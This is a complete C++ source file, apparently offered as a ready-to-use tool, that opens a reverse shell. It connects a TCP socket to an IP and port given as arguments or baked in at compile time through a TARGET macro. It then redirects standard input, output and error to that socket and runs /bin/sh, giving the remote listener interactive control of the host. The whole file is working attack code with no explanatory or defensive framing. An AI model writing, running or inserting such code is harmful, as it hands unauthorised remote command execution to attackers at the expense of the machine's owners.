#include <unistd.h>
#include <sys/socket.h>
#include <iostream>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <cstring>
#include <string>

int main(int argc, char* argv[]) {
    // 1. Accept ip and port from argv (preferred), or fall back to -DTARGET="ip:port"
    std::string ip;
    int port = 0;

    if (argc >= 3) {
        ip = argv[1];
        try {
            port = std::stoi(argv[2]);
        } catch (...) {
            std::cerr << "Invalid port argument\n";
            return 1;
        }
    } else {
#ifdef TARGET
        const std::string target = TARGET;
        auto pos = target.find(':');
        if (pos == std::string::npos) {
            std::cerr << "Invalid target format in TARGET macro\n";
            return 1;
        }
        ip = target.substr(0, pos);
        try {
            port = std::stoi(target.substr(pos + 1));
        } catch (...) {
            std::cerr << "Invalid port in TARGET macro\n";
            return 1;
        }
#else
        std::cerr << "Usage: " << (argc > 0 ? argv[0] : "listen") << " <ip> <port>\n";
        return 1;
#endif
    }

    if (port < 1 || port > 65535) {
        std::cerr << "Port out of range (1-65535)\n";
        return 1;
    }

    // 2. Create the socket
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        std::cerr << "Failed creating socket\n";
        return 1;
    }

    // 3. Set up address structure
    struct sockaddr_in addr;
    std::memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    if (inet_pton(AF_INET, ip.c_str(), &addr.sin_addr) <= 0) {
        std::cerr << "Invalid address/ Address not supported\n";
        close(sock);
        return 1;
    }

    // 4. Connect and redirect
    if (connect(sock, reinterpret_cast<sockaddr*>(&addr), sizeof(addr)) < 0) {
        std::cerr << "Failed to establish a connection\n";
        close(sock);
        return 1;
    }

    dup2(sock, STDIN_FILENO);
    dup2(sock, STDOUT_FILENO);
    dup2(sock, STDERR_FILENO);

    char *const shell[] = {(char*)"/bin/sh", (char*)nullptr};
    execvp(shell[0], shell);

    std::cerr << "Failed to execute shell\n";
    close(sock);
    return 1;
}